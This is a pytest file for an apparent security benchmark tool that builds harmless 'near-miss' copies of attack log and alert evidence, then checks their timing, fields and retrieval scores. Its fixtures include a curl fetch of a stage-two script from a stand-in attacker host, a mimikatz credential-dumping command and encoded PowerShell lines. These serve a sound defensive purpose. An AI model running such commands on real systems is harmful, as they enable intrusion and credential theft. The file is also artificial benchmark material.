"""Near-miss copies (EVO-20): NM-light and NM-heavy."""
from __future__ import annotations

import json
import re
import shutil

import pytest

from targeted_edits.common import benchmark_dir, card_key, load_json, read_csv, split_ids
from targeted_edits.generator import build_condition, cases_for, load_planners, variant_paths
from targeted_edits.near_miss import (
    GAP, PER_TARGET, RULES, Ledger, _incident_cards, _partial_json_fields, anchors, log_format, plan_near_miss, plan_step,
    rewritable, shift_card, shift_clock, shift_epoch,
)
from targeted_edits.targets import load_targets

from .conftest import RESULTS_REPO

OUT = RESULTS_REPO / "targeted_edits_out"
SELECTED = read_csv(OUT / "selected_cases.csv")
load_planners()
NM_CASES = cases_for("NM-heavy", SELECTED)


@pytest.fixture(scope="module")
def out_dir():
    d = benchmark_dir() / "data" / "mutations" / "_targeted_edits_pytest_nm"
    shutil.rmtree(d, ignore_errors=True)
    yield d
    shutil.rmtree(d, ignore_errors=True)


@pytest.fixture(scope="module")
def built(manifest, out_dir):
    return {cond: load_json(build_condition(cond, NM_CASES, manifest, out_dir)) for cond in PER_TARGET}


def _meta(out_dir, cond, case):
    return load_json(variant_paths(out_dir, cond, case)["meta"])


def _added(out_dir, cond, case):
    """Added-card records joined with the full card from the built input."""
    built = {c["evidence_id"]: c for c in load_json(variant_paths(out_dir, cond, case)["input"])["evidence_cards"]}
    return [{**built[a["evidence_id"]], **a} for a in _meta(out_dir, cond, case)["added"]]


def _cards(manifest, case):
    return {c["evidence_id"]: c for c in load_json(manifest.path_of(case, "input"))["evidence_cards"]}


# ------------------------------------------------------------------ targets
def test_targets_are_rewritable_and_follow_the_rule(manifest):
    check = rewritable(manifest)
    elig = [r for r in read_csv(OUT / "eligible_steps.csv") if r["sd_eligible_all"] == "True"]
    total = 0
    for case in NM_CASES:
        t = load_targets(edit="NM", case=case)
        c = load_targets(edit="NM", case=case, role="control")
        assert 1 <= len(t) <= 4, case
        assert all(check(case, x) for x in t), case
        assert sorted(x["step_id"] for x in t + c) == sorted(r["step_id"] for r in elig if r["case"] == case)
        total += len(t)
    assert total == 22 and len(NM_CASES) == 11


def test_case_without_a_rewritable_step_is_left_out():
    # The Solr config POST's body is not logged, so there is nothing to make harmless.
    assert "CVE-2017-12629-RCE" not in NM_CASES
    assert not load_targets(edit="NM", case="CVE-2017-12629-RCE")
    assert "CVE-2017-12629-RCE" not in cases_for("RAND-8", SELECTED)


def test_every_rule_case_is_a_near_miss_case():
    assert set(RULES) == set(NM_CASES)


# ------------------------------------------------------------------ counts
@pytest.mark.parametrize("cond", sorted(PER_TARGET))
def test_counts(built, out_dir, cond):
    for row in built[cond]["incidents"]:
        case = row["original_benchmark_case_id"]
        targets = load_targets(edit="NM", case=case)
        assert row["n_added_cards"] == PER_TARGET[cond] * len(targets), case
        per_step = {}
        for a in _meta(out_dir, cond, case)["added"]:
            per_step[a["target_step"]] = per_step.get(a["target_step"], 0) + 1
        assert per_step == {t["step_id"]: PER_TARGET[cond] for t in targets}, case
    assert sum(r["n_added_cards"] for r in built[cond]["incidents"]) == 22 * PER_TARGET[cond]


def test_light_is_the_first_copies_of_heavy(manifest, built, out_dir):
    key = lambda a: (a["origin"], a["line"], a["content"])  # noqa: E731
    for case in NM_CASES:
        heavy = {key(a) for a in _meta(out_dir, "NM-heavy", case)["added"]}
        light = {key(a) for a in _meta(out_dir, "NM-light", case)["added"]}
        assert light < heavy, case
        inc, gt = load_json(manifest.path_of(case, "input")), load_json(manifest.path_of(case, "ground_truth"))
        plan = plan_near_miss(case, {}, inc, gt, condition="NM-heavy", context={"manifest": manifest})["added"]
        first = {}
        for x in plan:
            first.setdefault(x.target_step, []).append(key(x.card))
        assert light == {k for v in first.values() for k in v[:2]}, case


def test_plan_is_deterministic(manifest):
    case = "python-demo"
    inc = load_json(manifest.path_of(case, "input"))
    a = plan_near_miss(case, {}, inc, {}, condition="NM-heavy", context={"manifest": manifest})
    b = plan_near_miss(case, {}, inc, {}, condition="NM-heavy", context={"manifest": manifest})
    assert [x.card for x in a["added"]] == [x.card for x in b["added"]]


# ------------------------------------------------------------------ what a copy is
@pytest.mark.parametrize("case", NM_CASES)
def test_copy_is_anchor_with_only_the_attack_detail_and_time_changed(manifest, built, out_dir, case):
    """Rebuild every copy from its anchor and provenance: nothing else may differ."""
    cards = _cards(manifest, case)
    rules = {r.kind: r for r in RULES[case]}
    for a in _added(out_dir, "NM-heavy", case):
        p = a["provenance"]
        anchor = cards[p["anchor_evidence_id"]]
        assert p["anchor_evidence_id"] in split_ids(
            next(t["proof_ids"] for t in load_targets(edit="NM", case=case) if t["step_id"] == a["target_step"]))
        assert p["attack_detail"][:200] not in a["content"]
        assert (a["card_type"], a["source_type"]) == (anchor["card_type"], anchor["source_type"])
        rule = rules[p["rule"]]
        assert rule.detail(a["content"]) is None, "the copy must not carry an attack detail"
        assert p["harmless_value"] in rule.values
        if log_format(anchor) == "alert":
            assert a["origin"].rsplit("#node=", 1)[0] == anchor["origin"].rsplit("#node=", 1)[0]
            continue
        expect = shift_card(anchor, p["time_offset_s"], p["line_offset"])
        expect["content"] = rule.rewrite(expect["content"], p["harmless_value"])
        assert a["origin"] == anchor["origin"]
        assert a["line"] == anchor["line"] + p["line_offset"]
        assert (a["content"], a["timestamp"]) == (expect["content"], expect["timestamp"]), p
        if anchor["content"].startswith("{") and not anchor["content"].endswith("[truncated]"):
            assert list(json.loads(a["content"])) == list(json.loads(anchor["content"])), "same fields"


ALERT_CASES = ["excytin-incident-5.alert-only", "excytin-incident-55.alert-evidence"]


@pytest.mark.parametrize("case", ALERT_CASES)
def test_alert_copy_is_the_same_alert_with_only_the_command_made_harmless(manifest, built, out_dir, case):
    """Behaviour: a reader sees the same alert (name, type, description, severity,
    device, accounts); only the command line differs, and it is harmless. Attacker
    IOCs (other processes, files, IPs, URLs) are gone."""
    from targeted_edits.near_miss import HARMLESS_ALERT_VALUES, _alert_entities, alert_command

    cards = _cards(manifest, case)
    for a in _added(out_dir, "NM-heavy", case):
        src = cards[a["provenance"]["anchor_evidence_id"]]
        new, old = _partial_json_fields(a["content"]), _partial_json_fields(src["content"])
        for key in ("alert_name", "display_name", "alert_type", "compromised_entity", "description", "severity"):
            if key in new and key in old:
                assert new[key] == old[key], (case, key)
        # every real alert has a severity; it is hidden only when DiagChain cuts the record
        assert new.get("severity") or a["content"].endswith("...[truncated]"), "copy without a severity"
        if old.get("severity"):
            assert a["provenance"]["severity_from"] == "shown"
        ents, old_ents = _alert_entities(a["content"]), _alert_entities(src["content"])
        assert set(ents) <= {"account", "host", "process"}, "attacker files, IPs and URLs are dropped"
        for kind in ("account", "host"):
            assert set(ents.get(kind, [])) <= set(old_ents.get(kind, [])), (case, kind)
        assert alert_command(a["content"]) == a["provenance"]["harmless_value"] in HARMLESS_ALERT_VALUES
        assert a["provenance"]["attack_detail"][:60] not in a["content"]


@pytest.mark.parametrize("case", ALERT_CASES)
def test_alert_copy_keeps_the_attackers_program_when_it_has_a_harmless_use(manifest, built, out_dir, case):
    """Behaviour: like the log copies, an alert copy keeps the program and changes only
    what it was told to do (curl -> curl to a Microsoft check URL, powershell ->
    get-date, shadow-copy deletion -> listing). Only programs with no harmless use
    (mimikatz) fall back to a system process."""
    from targeted_edits.near_miss import BENIGN_PROCESSES, HARMLESS_COMMANDS, program

    for a in _added(out_dir, "NM-heavy", case):
        attack, harmless = a["provenance"]["attack_detail"], a["provenance"]["harmless_value"]
        if program(attack) in HARMLESS_COMMANDS:
            assert harmless in HARMLESS_COMMANDS[program(attack)], (attack, harmless)
        else:
            assert program(attack) == "mimikatz.exe" and harmless in BENIGN_PROCESSES, attack


@pytest.mark.parametrize("case", ALERT_CASES)
def test_alert_copy_keeps_ecrags_security_bonus(manifest, built, out_dir, case):
    """Behaviour: the copy looks as security-relevant to ECRAG as its source, so it
    competes in search. (The Dec 3 copies dropped from 3.0 to 2.4 and fell to about
    60th place in incident 5.)"""
    from evidence_centric_rag import card_security_bonus

    cards = _cards(manifest, case)
    for a in _added(out_dir, "NM-heavy", case):
        src = cards[a["provenance"]["anchor_evidence_id"]]
        assert card_security_bonus(a) >= card_security_bonus(src), (case, a["provenance"]["harmless_value"])


def test_cut_off_severity_comes_from_the_case():
    """Behaviour: an alert cut off before its severity still gets a real one, taken
    from the same alert elsewhere in the case, else the case's usual severity."""
    from targeted_edits.near_miss import alert_severity

    cut = {"content": '{"alert_name": "A", "entities": "{\\"host\\": [\\"h ...[truncated]'}
    case = [{"content": '{"alert_name": "A", "severity": "High"}'},
            {"content": '{"alert_name": "B", "severity": "Low"}'}, {"content": '{"alert_name": "C", "severity": "Low"}'}]
    assert alert_severity({"content": '{"alert_name": "A", "severity": "Medium"}'}, case) == ("Medium", "shown")
    assert alert_severity(cut, case) == ("High", "same alert name")
    assert alert_severity(cut, case[1:]) == ("Low", "case most common")
    assert alert_severity(cut, []) == (None, "unknown")


@pytest.mark.parametrize("content,expect", [
    # first command line that is not a system parent process
    ('{"alert_name": "x", "entities": "{\\"process\\": [\\"2880__2024-07-02t07:28:40.71z__svchost.exe -k netsvcs\\", '
     '\\"svchost.exe\\", \\"12412__2024-07-02t09:47:16.33z__\\\\\\"powershell.exe\\\\\\" -noexit\\"]}"}',
     '"powershell.exe" -noexit'),
    # entities cut off inside the command: the visible part is the detail
    ('{"alert_name": "x", "entities": "{\\"host\\": [\\"h\\"], \\"process\\": [\\"6808__2024-07-02t09:48:12.76z__powershell.exe -encodedcommand qwa6 ...[truncated]',
     "powershell.exe -encodedcommand qwa6"),
    # a bare process name only
    ('{"alert_name": "x", "entities": "{\\"process\\": [\\"vssblatemp.exe\\"]}"}', "vssblatemp.exe"),
    # not an alert
    ('{"evt.type": "execve"}', None),
])
def test_alert_command_reads_the_attack_command(content, expect):
    from targeted_edits.near_miss import alert_command

    got = alert_command(content) if '"alert_name"' in content else None
    assert got == expect


@pytest.mark.parametrize("cmd,prog", [
    ('"powershell.exe" -noexit', "powershell.exe"), ("curl http://x", "curl"),
    ("C:\\Windows\\System32\\VSSADMIN.EXE list shadows", "vssadmin.exe"), ("", ""),
])
def test_program_name(cmd, prog):
    from targeted_edits.near_miss import program
    assert program(cmd) == prog


def test_harmless_commands_are_clean_and_keep_the_program():
    from targeted_edits.near_miss import ALERT_RULE, HARMLESS_COMMANDS, harmless_commands, program

    for prog, values in HARMLESS_COMMANDS.items():
        for v in values:
            alert = '{"alert_name": "x", "entities": "{\\"process\\": [\\"1__2024-01-01t00:00:00z__' + v + '\\"]}"}'
            assert ALERT_RULE.detail(alert) is None, v
            assert program(v) == prog or (prog == "vssblatemp.exe" and program(v) == "vssadmin.exe")
    assert harmless_commands("mimikatz.exe sekurlsa::logonpasswords") == harmless_commands("unknown.exe")


@pytest.mark.parametrize("bad", [
    lambda attack: (attack,),                                  # the attack command itself
    lambda attack: ("curl http://evil.example/stage2.ps1",),   # a different attack command
])
def test_known_bad_alert_copy_that_still_attacks_is_refused(manifest, monkeypatch, bad):
    """Known-bad (EVO-22): a copy whose command is not one of the vetted harmless
    commands is refused, whether or not it repeats the original attack text."""
    from targeted_edits import near_miss

    case = "excytin-incident-5.alert-only"
    cards = _cards(manifest, case)
    step = next(t for t in load_targets(edit="NM", case=case) if t["step_id"] == "G050")
    monkeypatch.setattr(near_miss, "harmless_commands", bad)
    with pytest.raises(AssertionError, match="still carries"):
        plan_step(case, step, cards, Ledger(_incident_cards(manifest, case)), 2)


def test_light_copies_of_a_single_card_step_straddle_the_original(manifest, built, out_dir):
    """Behaviour: with 2 copies of a one-card step, one comes before and one after it,
    unless another step's card leaves room on one side only."""
    seen = 0
    for case in NM_CASES:
        by_step = {}
        for a in _meta(out_dir, "NM-light", case)["added"]:
            by_step.setdefault(a["target_step"], []).append(a["provenance"])
        for step, provs in by_step.items():
            if len({p["anchor_evidence_id"] for p in provs}) == 1:
                seen += 1
                if provs[0]["sides"] == "both":
                    assert sorted(p["time_offset_s"] > 0 for p in provs) == [False, True], (case, step)
                else:
                    assert {p["time_offset_s"] > 0 for p in provs} == {provs[0]["sides"] == "after"}, (case, step)
    assert seen >= 5


def test_alert_copies_get_unused_node_ids(manifest, built, out_dir):
    for case in ("excytin-incident-5.alert-only", "excytin-incident-55.alert-evidence"):
        used = {c["origin"] for c in _incident_cards(manifest, case)}
        new = [a["origin"] for a in _meta(out_dir, "NM-heavy", case)["added"]]
        assert len(set(new)) == len(new) and not set(new) & used


@pytest.mark.parametrize("case", NM_CASES)
def test_lines_and_counters_are_unused_in_every_tier(manifest, built, out_dir, case):
    tier_cards = _incident_cards(manifest, case)
    used = {(c["origin"], c["line"]) for c in tier_cards if isinstance(c.get("line"), int)}
    keys = {card_key(c) for c in tier_cards}
    counter = re.compile(r'"(?:evt\.num|frame\.number)": "?(\d+)')
    used_counters = {(c["origin"], m.group(1)) for c in tier_cards if (m := counter.search(c["content"]))}
    for a in _meta(out_dir, "NM-heavy", case)["added"]:
        assert card_key(a) not in keys
        if isinstance(a["line"], int):
            assert (a["origin"], a["line"]) not in used
        m = counter.search(a["content"])
        if m:
            assert (a["origin"], m.group(1)) not in used_counters


def test_copies_stay_near_the_original(built, out_dir):
    for case in NM_CASES:
        for a in _meta(out_dir, "NM-heavy", case)["added"]:
            p = a["provenance"]
            fmt = "alert" if p["rule"].startswith("alert") else None
            gap = GAP[fmt] if fmt else max(v for k, v in GAP.items() if k != "alert")
            assert 0 < abs(p["time_offset_s"]) <= 4 * gap, p


def test_no_copy_crosses_a_card_of_another_step(manifest, built, out_dir):
    """Behaviour: on the streaming timeline, no copy lands on the far side of a card
    of another step (a copy of a step must not come after the next step's proof).
    Before Dec 4, 42 of 176 heavy copies did: python-demo copies before the session's
    login line (the blind-test judges noticed), and alerts spaced by whole seconds
    though incident 5's alerts show microseconds."""
    from targeted_edits.common import sorted_steps, step_evidence_ids
    from targeted_edits.near_miss import stream_clock

    checked = 0
    for cond in PER_TARGET:
        for case in NM_CASES:
            inc, gt = load_json(manifest.path_of(case, "input")), load_json(manifest.path_of(case, "ground_truth"))
            clock = stream_clock(inc, gt)
            proof = {str(s["step_id"]): set(step_evidence_ids(s)) for s in sorted_steps(gt)}
            for a in _meta(out_dir, cond, case)["added"]:
                p, sid = a["provenance"], a["target_step"]
                t = clock[p["anchor_evidence_id"]]
                lo, hi = sorted((t, t + p["time_offset_s"]))
                crossed = [e for o, ids in proof.items() if o != sid for e in ids - proof[sid]
                           if clock.get(e) is not None and lo < clock[e] < hi]
                assert not crossed, (cond, case, sid, p["anchor_evidence_id"], p["time_offset_s"], crossed)
                assert p["room_for_copies"], (cond, case, sid)
                checked += 1
    assert checked >= 200


def test_copies_stay_within_half_the_room_on_their_side(manifest, built, out_dir):
    """The farthest copy stays within half the time to the nearest card of another
    step on its own side (or at the original's finest time step)."""
    from targeted_edits.common import sorted_steps, step_evidence_ids
    from targeted_edits.near_miss import card_resolution, stream_clock

    for case in NM_CASES:
        inc, gt = load_json(manifest.path_of(case, "input")), load_json(manifest.path_of(case, "ground_truth"))
        clock = stream_clock(inc, gt)
        cards = _cards(manifest, case)
        proof = {str(s["step_id"]): set(step_evidence_ids(s)) for s in sorted_steps(gt)}
        for a in _meta(out_dir, "NM-heavy", case)["added"]:
            p, sid = a["provenance"], a["target_step"]
            t, off = clock[p["anchor_evidence_id"]], p["time_offset_s"]
            side = [abs(clock[e] - t) for o, ids in proof.items() if o != sid for e in ids - proof[sid]
                    if clock.get(e) is not None and (clock[e] - t) * off > 0]
            if side:
                res = card_resolution(cards[p["anchor_evidence_id"]])
                assert abs(off) <= max(min(side) / 2, res) + 1e-5, (case, sid, p, min(side))   # epoch floats


def test_an_original_with_no_room_gets_no_copies_and_its_share_moves():
    """python-demo G06: one original sits 2 ms after a login line and 2.4 ms before
    another step's card in a 1 ms log; the other original has seconds of room."""
    from targeted_edits.near_miss import anchor_spacing

    assert anchor_spacing("app", 10.0, [9.998, 10.0024], 4)[2] is False
    gap, sides, fits = anchor_spacing("app", 20.0, [18.99, 23.0], 8)
    assert fits and sides == "both" and gap * 4 <= 0.505
    gap, sides, fits = anchor_spacing("app", 30.0, [29.999, 33.0], 8)
    assert fits and sides == "after" and gap * 8 <= 1.5 + 1e-9
    assert anchor_spacing("alert", 5.0, [4.0, 6.0], 8, res=1e-6)[2] is True
    assert anchor_spacing("alert", 5.0, [4.0, 6.0], 8)[2] is False


def test_line_order_fallback_is_rare(built, out_dir):
    added = [a for case in NM_CASES for a in _meta(out_dir, "NM-heavy", case)["added"]]
    flagged = sum(not a["provenance"]["line_in_time_order"] for a in added)
    assert flagged / len(added) <= 0.15, f"{flagged}/{len(added)} copies out of time order"


def test_builds_pass_checks_and_copies_not_cited(built, out_dir):
    for cond in PER_TARGET:
        for case in NM_CASES:
            meta = _meta(out_dir, cond, case)
            assert meta["problems"] == [], (cond, case)
            assert meta["target_steps"] == [t["step_id"] for t in load_targets(edit="NM", case=case)]


# ------------------------------------------------------------------ helpers and known-bad
def test_shift_clock_keeps_format_and_carries():
    assert shift_clock("2025-01-09 23:59:59.900000000", 0.5) == "2025-01-10 00:00:00.400000000"
    assert shift_clock("00:00:00.25", -0.5) == "23:59:59.75"
    assert shift_clock("2025-05-30 17:03:20,453", -2) == "2025-05-30 17:03:18,453"
    assert shift_epoch("1736705590.295467000", -2) == "1736705588.295467000"
    with pytest.raises(ValueError):
        shift_clock("Jan 9 2025", 1)


def test_unknown_format_is_refused():
    with pytest.raises(ValueError, match="no time handler"):
        log_format({"evidence_id": "X", "content": "plain text with no clock"})


def test_step_without_anchor_is_refused(manifest):
    case = "CVE-2023-49070"  # G01: JVM socket calls only, nothing to make harmless
    cards = _cards(manifest, case)
    step = {"step_id": "G01", "proof_ids": "E0001;E0002;E0003"}
    assert not anchors(case, [cards[e] for e in split_ids(step["proof_ids"])])
    with pytest.raises(ValueError, match="no proof card carries a detail"):
        plan_step(case, step, cards, Ledger(_incident_cards(manifest, case)), 8)


def test_rejects_case_without_targets(manifest):
    with pytest.raises(ValueError, match="no near-miss targets"):
        plan_near_miss("CVE-2017-12629-RCE", {}, {"evidence_cards": []}, {}, condition="NM-heavy",
                       context={"manifest": manifest})


def test_harmless_alert_processes_have_no_backslash():
    from targeted_edits.near_miss import BENIGN_PROCESSES
    assert not any("\\" in p for p in BENIGN_PROCESSES), "a backslash breaks the escaped entities text"


def test_harmless_values_carry_no_attack_detail():
    for case, rules in RULES.items():
        for rule in rules:
            for v in rule.values:
                assert rule.detail(rule.rewrite(f"x {v} y", v) if rule.kind.endswith("parameter") else v) is None, (case, v)
